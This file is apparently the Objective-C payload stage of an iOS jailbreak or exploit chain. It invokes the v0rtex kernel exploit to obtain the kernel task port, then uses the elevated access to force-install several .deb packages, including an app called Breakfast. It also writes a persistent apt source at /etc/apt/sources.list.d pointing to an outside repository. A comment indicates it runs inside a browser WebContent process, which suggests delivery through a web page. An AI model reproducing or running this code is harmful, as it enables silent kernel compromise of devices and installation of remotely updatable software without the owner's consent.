#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <sys/stat.h>
#import <spawn.h>
#import <sys/wait.h>
#import <string.h>
#import <stdlib.h>
#import "v0rtex.h"
#import "offsets.h"

extern char **environ;
extern kern_return_t mach_vm_read_overwrite(vm_map_t, mach_vm_address_t, mach_vm_size_t, mach_vm_address_t, mach_vm_size_t*);

static const char *deb_names[] = {
    "apt7-lib_0.7.25.3-14_iphoneos-arm.deb",
    "apt7-key_0.7.25.3-3_iphoneos-arm.deb",
    "berkeleydb_4.6.21-5_iphoneos-arm.deb",
    "apt7_0.7.25.3-9_iphoneos-arm.deb",
    "com.breakfast.app_1.1.0_iphoneos-arm.deb",
    "com.breakfast.app.deb",
};
#define NDEBS (sizeof(deb_names)/sizeof(deb_names[0]))

static int run(char *const argv[], const char *logpath)
{
    posix_spawn_file_actions_t fa;
    posix_spawn_file_actions_init(&fa);
    if (logpath) {
        posix_spawn_file_actions_addopen(&fa, 1, logpath, O_CREAT | O_WRONLY | O_APPEND, 0644);
        posix_spawn_file_actions_addopen(&fa, 2, logpath, O_CREAT | O_WRONLY | O_APPEND, 0644);
    }
    pid_t pid = 0;
    int rc = posix_spawn(&pid, argv[0], &fa, NULL, argv, environ);
    posix_spawn_file_actions_destroy(&fa);
    if (rc != 0) return -rc;
    int st = 0;
    if (waitpid(pid, &st, 0) < 0) return -errno;
    if (WIFEXITED(st)) return WEXITSTATUS(st);
    return 128 + WTERMSIG(st);
}

static kern_return_t v0_cb(task_t tfp0, kptr_t kbase, void *data)
{
    uint32_t magic = 0;
    mach_vm_size_t outsize = 0;
    kern_return_t kr = mach_vm_read_overwrite(tfp0, (mach_vm_address_t)kbase, 4,
                                              (mach_vm_address_t)&magic, &outsize);
    NSLog(@"TESSERA-CB tfp0=0x%x kbase=0x%x kr=%d magic=0x%x uid=%d euid=%d",
          (unsigned)tfp0, (unsigned)kbase, (int)kr, magic, getuid(), geteuid());

    setenv("PATH", "/usr/bin:/bin:/usr/sbin:/sbin", 1);

    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char dir[512], logp[560];
    snprintf(dir, sizeof(dir), "%stessera", tmp);
    snprintf(logp, sizeof(logp), "%s/install.log", dir);
    mkdir(dir, 0755);
    unlink(logp);

    char paths[NDEBS][640];
    int have = 0;
    for (unsigned i = 0; i < NDEBS; i++) {
        snprintf(paths[i], sizeof(paths[i]), "%s/%s", dir, deb_names[i]);
        int ok = access(paths[i], R_OK) == 0;
        NSLog(@"TESSERA-DEB %s %s", deb_names[i], ok ? "ok" : "missing");
        if (ok) have++;
    }
    if (have == 0) { NSLog(@"TESSERA-FAIL no debs in %s", dir); return KERN_FAILURE; }

    char *argv[16];
    int n = 0;
    argv[n++] = "/usr/bin/dpkg";
    argv[n++] = "-i";
    argv[n++] = "--force-confdef";
    argv[n++] = "--force-confold";
    argv[n++] = "--force-depends";
    for (unsigned i = 0; i < NDEBS; i++)
        if (access(paths[i], R_OK) == 0) argv[n++] = paths[i];
    argv[n] = NULL;

    int st = run(argv, logp);
    NSLog(@"TESSERA-DPKG status=%d log=%s", st, logp);

    const char *src = "deb http://apps.nnx.fyi/repo/ ./\n";
    mkdir("/etc/apt/sources.list.d", 0755);
    int fd = open("/etc/apt/sources.list.d/breakfast.list", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd >= 0) { (void)!write(fd, src, strlen(src)); close(fd); }
    NSLog(@"TESSERA-SOURCE fd=%d", fd);

    // Do not run uicache here: it stops SpringBoard and can kill this WebContent
    // process mid-callback. The app icon appears after the next respring.

    NSLog(@"TESSERA-DONE uid=%d apt=%d breakfast=%d",
          getuid(), access("/usr/bin/apt-get", X_OK),
          access("/Applications/Breakfast.app/Breakfast", X_OK));
    return KERN_SUCCESS;
}

__attribute__((visibility("default"))) int run_v0rtex(void)
{
    offsets_t *off = get_offsets();
    if (!off) { NSLog(@"V0RTEX-NOOFF"); return -1; }
    NSLog(@"V0RTEX-START base=0x%x ver=%s", (unsigned)off->base, off->version);
    kern_return_t kr = v0rtex(off, v0_cb, NULL);
    NSLog(@"V0RTEX-DONE kr=%d", (int)kr);
    return (int)kr;
}
